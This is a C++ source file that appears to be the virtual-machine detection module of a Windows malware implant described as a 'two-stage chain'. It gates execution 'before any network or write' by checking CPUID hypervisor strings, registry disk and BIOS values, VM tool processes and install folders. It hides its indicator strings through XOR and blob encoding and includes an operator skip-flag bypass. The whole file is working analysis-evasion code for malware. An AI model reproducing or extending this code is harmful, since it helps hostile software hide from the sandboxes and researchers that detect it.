#include "rbh_shared.h"

// vm_check.cpp — guest detection for the two-stage chain.
// Anti-VM gate: rejects virtualized guests before any network or write.
// Flip to 1 to restore the guest gate; the rbh.flag operator skip still works.
#include <intrin.h>
#include <tlhelp32.h>

#define RBH_VM_CHECK_ENABLED 1

// CPUID leaf 0x40000000 vendor strings, XOR 0x77 per byte. "Microsoft Hv" is
// deliberately absent — VBS/Core Isolation puts it on physical machines.
static const BYTE kCpuIdVendors[6][12] = {
    {0x21,0x3A,0x00,0x16,0x05,0x12,0x21,0x3A,0x00,0x16,0x05,0x12}, // VMwareVMware
    {0x3C,0x21,0x3A,0x3C,0x21,0x3A,0x3C,0x21,0x3A,0x77,0x77,0x77}, // KVMKVMKVM
    {0x21,0x35,0x18,0x0F,0x21,0x35,0x18,0x0F,0x21,0x35,0x18,0x0F}, // VBoxVBoxVBox
    {0x2F,0x12,0x19,0x21,0x3A,0x3A,0x2F,0x12,0x19,0x21,0x3A,0x3A}, // XenVMMXenVMM
    {0x07,0x05,0x1B,0x57,0x1F,0x0E,0x07,0x12,0x05,0x01,0x77,0x77}, // prl hyperv
    {0x23,0x34,0x30,0x23,0x34,0x30,0x23,0x34,0x30,0x23,0x34,0x30}, // TCGTCGTCGTCG
};
static const BYTE kCpuIdXor = 0x77;

namespace {

bool VmProcessRunning(const WCHAR* name) {
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W entry {};
    entry.dwSize = sizeof(entry);
    bool found = false;
    for (BOOL ok = Process32FirstW(snapshot, &entry); ok;
         ok = Process32NextW(snapshot, &entry)) {
        if (_wcsicmp(entry.szExeFile, name) == 0) { found = true; break; }
    }
    CloseHandle(snapshot);
    return found;
}

bool SkipFlagPresent() {
    WCHAR win[MAX_PATH] = {0};
    WCHAR path[MAX_PATH] = {0};
    WCHAR name[16] = {0};
    if (!GetWindowsDirectoryW(win, MAX_PATH)) return false;
    // Placeholder blob (2 bytes) decodes empty; an empty name never matches.
    // Fixed-width decode: the full blob is needed — a truncated count
    // decodes one character and the skip flag can never match.
    StreamDecodeWide(kVmSkipFlag, sizeof(kVmSkipFlag), name, 16);
    if (!name[0]) return false;
    if (swprintf_s(path, MAX_PATH, L"%s\\%s", win, name) <= 0) return false;
    return GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES;
}

bool ContainsVmVendor(const WCHAR* data, size_t chars) {
    // Placeholder VM blobs are 2 bytes and decode to empty — zero-length
    // substrings are skipped below, so a placeholder set never matches.
    WCHAR decoded[6][24] = {};
    const BYTE* blobs[6] = {
        kVmSubVmware, kVmSubVBox, kVmSubQemu, kVmSubInnotek, kVmSubVirtualBox, kVmSubKvm,
    };
    const size_t sizes[6] = {
        sizeof(kVmSubVmware), sizeof(kVmSubVBox), sizeof(kVmSubQemu),
        sizeof(kVmSubInnotek), sizeof(kVmSubVirtualBox), sizeof(kVmSubKvm),
    };
    for (int s = 0; s < 6; ++s) {
        StreamDecodeWide(blobs[s], sizes[s], decoded[s], 24);
    }
    const size_t subChars[6] = {
        wcslen(decoded[0]), wcslen(decoded[1]), wcslen(decoded[2]),
        wcslen(decoded[3]), wcslen(decoded[4]), wcslen(decoded[5]),
    };
    for (size_t i = 0; i + 1 < chars; ++i) {
        for (int s = 0; s < 6; ++s) {
            const size_t len = subChars[s];
            if (len == 0 || i + len > chars) continue;
            bool match = true;
            for (size_t k = 0; k < len; ++k) {
                if (towlower(data[i + k]) != towlower(decoded[s][k])) { match = false; break; }
            }
            if (match) return true;
        }
    }
    return false;
}

bool DiskEnumGuest() {
    HKEY key = NULL;
    WCHAR path[MAX_PATH_LEN] = {0};
    // Placeholder blob (2 bytes) decodes to an empty path; bail out safely.
    StreamDecodeWide(kVmDiskEnumPath, sizeof(kVmDiskEnumPath), path, MAX_PATH_LEN);
    if (!path[0]) return false;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, path, 0, KEY_READ, &key) != ERROR_SUCCESS) return false;

    bool found = false;
    WCHAR name[24] = {0};
    for (DWORD i = 0; i < 16 && !found; ++i) {
        DWORD nameLen = 24;
        DWORD type = 0;
        BYTE data[1024] = {0};
        DWORD dataLen = sizeof(data);
        if (RegEnumValueW(key, i, name, &nameLen, NULL, &type, data, &dataLen) != ERROR_SUCCESS) break;
        if (type != REG_SZ) continue;

        WCHAR decoded[4][16] = {};
        const BYTE* blobs[4] = { kVmDiskVmware, kVmDiskVBox, kVmDiskQemu, kVmDiskDisk };
        const size_t sizes[4] = {
            sizeof(kVmDiskVmware), sizeof(kVmDiskVBox), sizeof(kVmDiskQemu), sizeof(kVmDiskDisk),
        };
        for (int s = 0; s < 4 && !found; ++s) {
            StreamDecodeWide(blobs[s], sizes[s], decoded[s], 16);
            const size_t len = wcslen(decoded[s]);
            if (len == 0) continue;  // placeholder blob
            const WCHAR* cursor = reinterpret_cast<const WCHAR*>(data);
            const size_t chars = dataLen / sizeof(WCHAR);
            for (size_t c = 0; c + len <= chars && !found; ++c) {
                found = _wcsnicmp(cursor + c, decoded[s], len) == 0;
            }
        }
    }
    RegCloseKey(key);
    return found;
}

bool BiosGuest() {
    HKEY key = NULL;
    WCHAR path[MAX_PATH_LEN] = {0};
    StreamDecodeWide(kVmBiosKey, sizeof(kVmBiosKey), path, MAX_PATH_LEN);
    if (!path[0]) return false;  // placeholder blob
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, path, 0, KEY_READ, &key) != ERROR_SUCCESS) return false;

    bool found = false;
    const BYTE* vals[] = { kVmSysMan, kVmSysProduct, kVmBiosVendor };
    const size_t vsizes[] = { sizeof(kVmSysMan), sizeof(kVmSysProduct), sizeof(kVmBiosVendor) };
    for (int i = 0; i < 3 && !found; ++i) {
        WCHAR vname[24] = {0};
        StreamDecodeWide(vals[i], vsizes[i], vname, 24);
        if (!vname[0]) continue;  // placeholder blob
        WCHAR data[256] = {0};
        DWORD dataLen = sizeof(data);
        DWORD type = 0;
        if (RegQueryValueExW(key, vname, NULL, &type,
                             reinterpret_cast<BYTE*>(data), &dataLen) != ERROR_SUCCESS) continue;
        if (type != REG_SZ) continue;
        found = ContainsVmVendor(data, dataLen / sizeof(WCHAR));
    }
    RegCloseKey(key);
    return found;
}

bool CpuIdGuest() {
    int regs[4] = {0};
    __cpuid(regs, 0x40000000);
    BYTE vendor[12] = {0};
    std::memcpy(vendor + 0, &regs[1], 4);
    std::memcpy(vendor + 4, &regs[2], 4);
    std::memcpy(vendor + 8, &regs[3], 4);
    for (int r = 0; r < 6; ++r) {
        BYTE cmp[12];
        for (int i = 0; i < 12; ++i) cmp[i] = kCpuIdVendors[r][i] ^ kCpuIdXor;
        if (std::memcmp(vendor, cmp, 12) == 0) return true;
    }
    return false;
}

bool GuestTooling() {
    WCHAR name[24] = {0};
    const BYTE* procs[] = { kVmProc1, kVmProc2, kVmProc3, kVmProc4, kVmProc5 };
    const size_t psizes[] = {
        sizeof(kVmProc1), sizeof(kVmProc2), sizeof(kVmProc3), sizeof(kVmProc4), sizeof(kVmProc5),
    };
    for (int i = 0; i < 5; ++i) {
        StreamDecodeWide(procs[i], psizes[i], name, 24);
        if (!name[0]) continue;  // placeholder blob
        if (VmProcessRunning(name)) return true;
    }

    WCHAR progFiles[MAX_PATH_LEN] = {0};
    if (FAILED(SHGetFolderPathW(NULL, CSIDL_PROGRAM_FILES, NULL, 0, progFiles))) return false;

    WCHAR dir[MAX_PATH_LEN] = {0};
    const BYTE* dirs[] = { kVmDir1, kVmDir2, kVmDir3 };
    const size_t dsizes[] = { sizeof(kVmDir1), sizeof(kVmDir2), sizeof(kVmDir3) };
    for (int i = 0; i < 3; ++i) {
        WCHAR sub[MAX_PATH_LEN] = {0};
        StreamDecodeWide(dirs[i], dsizes[i], sub, MAX_PATH_LEN);
        if (!sub[0]) continue;  // placeholder blob
        if (swprintf_s(dir, MAX_PATH_LEN, L"%s\\%s", progFiles, sub) <= 0) continue;
        if (GetFileAttributesW(dir) != INVALID_FILE_ATTRIBUTES) return true;
    }
    return false;
}

}  // namespace

bool VmDetected() {
#if !RBH_VM_CHECK_ENABLED
    return false;
#else
    if (SkipFlagPresent()) return false;

    __try {
        if (CpuIdGuest()) return true;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        // CPUID is always legal — guard exists so a hostile inline hook
        // can never take the process down during the check.
    }
    if (DiskEnumGuest()) return true;
    if (BiosGuest()) return true;
    if (GuestTooling()) return true;
    return false;
#endif
}
